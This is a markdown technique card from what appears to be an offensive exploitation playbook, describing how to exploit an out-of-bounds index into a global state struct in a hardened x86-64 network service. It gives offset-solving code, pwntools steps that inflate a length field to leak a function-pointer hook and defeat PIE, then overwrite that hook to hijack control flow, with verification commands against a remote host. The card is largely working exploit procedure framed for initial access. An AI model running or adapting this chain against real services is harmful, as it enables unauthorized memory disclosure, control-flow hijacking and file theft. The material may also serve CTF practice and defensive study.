---
id: oob-struct-table-index-alias-length-and-hook
name: oob-struct-table-index-alias-length-and-hook
status: library
category: pwn
phase: initial-access
tags: [pwn, oob-index, global-state-struct, pie-leak, function-pointer, hook-overwrite, stack-canary, full-relro]
conditions_tested:
  - "Stripped x86-64 PIE ELF, full RELRO, NX, stack canary, text line protocol over TCP (container). Global state struct of ~0x2f0 bytes containing an 8-entry table of 0x18-byte records, a length field, a media buffer and a function-pointer hook."
limitations:
  - "Worked only because the validated index (upper-bound only) wrapped into fields of the same global struct, with no mapping hazards; larger indices leaving the struct would fault."
  - "Hook overwrite wrote 16 bytes (memset plus name copy), so adjacent fields after the 8-byte hook were clobbered; tested only where that was harmless."
  - "Target function was an existing unreachable internal function that reads a file and writes it back; arbitrary-code execution was not needed or tried."
targets_validated_on: 1
last_verified: 2026-12-03
mitre_attack: [T1190, T1203]
---

## Trigger

A protocol command registers a record into an `N`-entry table inside a global
state struct and validates the index only against an upper bound far above
`N` (for example `idx <= 0x7f` for an 8-entry table). Record writes happen at
`state + BASE + idx*STRIDE`, so chosen indices alias other fields of the same
struct: a length field (enabling an over-read) and a function-pointer hook
(enabling a redirect). The target has PIE, canary and full RELRO, so a stack
or GOT route is not needed; the leak comes from the struct itself.

### Fast applicability check

```bash
objdump -d -M intel $BIN | grep -nE 'imul .*,0x18|lea .*\*[0-9]\]' | head      # table index scaling
objdump -d -M intel $BIN | grep -nE 'cmp .*,0x7f|cmp .*,0x(ff|3f)' | head      # upper-bound-only check
```

Compute offsets for candidate indices: `off(idx) = BASE + idx*STRIDE`. Look
for `idx` where `entry + field_offset` hits a length/hook field.

**Positive signal:** a reachable index whose record fields (rate/length word,
name bytes) coincide with a length variable and with a pointer slot.
**Negative signal:** a lower-bound or exact `< N` check, or the struct is on the
heap with randomised neighbours.

## Prerequisites

| Requirement | Detail |
|---|---|
| Access level | Anonymous TCP client |
| Network position | Reachable service port of the instance |
| Tools required | objdump/Ghidra for offsets, pwntools (`remote`, or `process` with PTY for local test) |
| Credentials | None (protocol may require a handshake nonce echoed back) |

## Procedure

### Step 1: Map the struct and solve for indices

From the disassembly, write the record layout (which bytes the name, clock,
channel fields occupy) and the struct offsets of `len`, the buffer and the hook.

```python
BASE, STRIDE = $TABLE_BASE, $STRIDE
idx_len  = ($LEN_OFF  - BASE + $FIELD_OFF_LEN)  // STRIDE   # record's 32-bit field aliases len
idx_hook = ($HOOK_OFF - BASE) // STRIDE                       # record's name aliases the hook
assert (BASE + idx_len*STRIDE + $FIELD_OFF_LEN) == $LEN_OFF
assert (BASE + idx_hook*STRIDE) == $HOOK_OFF
```

### Step 2: Handshake and register a legitimate record

Complete any handshake (echo the server nonce), register one valid entry,
and select it, so the state machine reaches the phase where the later
commands are allowed.

### Step 3: Inflate the length field and leak the hook

Register at `idx_len` with a numeric field equal to the leak size that covers
the hook's position in the output buffer, then issue the read-back command.

```python
p.sendline(b"RTMAP %d PCMU/%d" % (idx_len, LEAK_LEN))   # LEAK_LEN > HOOK_OFF-BUF_OFF+8
p.sendline(b"FLUSH"); n = int(re.match(rb"\+FRAME (\d+)", p.recvline()).group(1))
raw = p.recvn(n)
hook = int.from_bytes(raw[$HOOK_OFF-$BUF_OFF:][:8], "little")
base = hook - $DEFAULT_HOOK_OFFSET          # PIE base
```

### Step 4: Overwrite the hook with the target function and trigger it

Register at `idx_hook` with a hex-encoded name equal to the target's absolute
address (little-endian, allowed length 8 or more), then trigger the command
that calls the hook.

```python
target = base + $TARGET_FUNC_OFFSET
p.sendline(b"RTMAP %d 0x%s/8000" % (idx_hook, target.to_bytes(8,'little').hex().encode()))
p.sendline(b"STREAM x")
```

**Expected output pattern:**
```
+OK RTMAP ...
+TAP <secret read by the internal function>
```

## Expected success signal

The leaked hook value is a plausible PIE-region address whose low 12 bits
equal the default hook's low bits, and after the overwrite the next trigger
produces output only the internal function can emit.

## Verification

Run locally under a PTY with the secret file pointed at a test value
(`FLAG_FILE=/tmp/test` if the program honours it) and confirm the same chain
prints the test value; then repeat against the live instance.

```bash
FLAG_FILE=/tmp/t python3 solve.py ./$BIN
python3 solve.py remote $HOST $PORT
```

**Confirmed when:** local run prints the test value and the leaked base is
page aligned (`base & 0xfff == 0`).

## Alternative approaches

| Tool | Command | Notes |
|---|---|---|
| Overwrite hook with a libc/one-gadget address | needs a libc leak | Only if no internal useful function exists |
| Heap-spray / no-leak brute | n/a | Unneeded; leak comes from the struct over-read |
| Index fuzzing | send `RTMAP i ...` for all i up to the bound and diff `FLUSH` | Finds aliases without full reversing |

## Known false positives

- A leak that is not page-aligned after subtracting the default offset means
  the wrong default offset was used.
- Output of the over-read that is all zeros means the length field was not
  changed (wrong index or field half).
- Registrations that fail the handshake nonce appear as protocol errors, not
  memory errors.

## Failures

- Overwriting with a name longer than 8 bytes may clobber the next field;
  keep the record write size in mind when picking `idx_hook`.
- Local PTY needed: without `stdin=PTY` the line-buffered service may not respond.

## Stop conditions

If the leak does not move with the length value after two attempts at
different indices, recompute offsets from the disassembly before testing more.
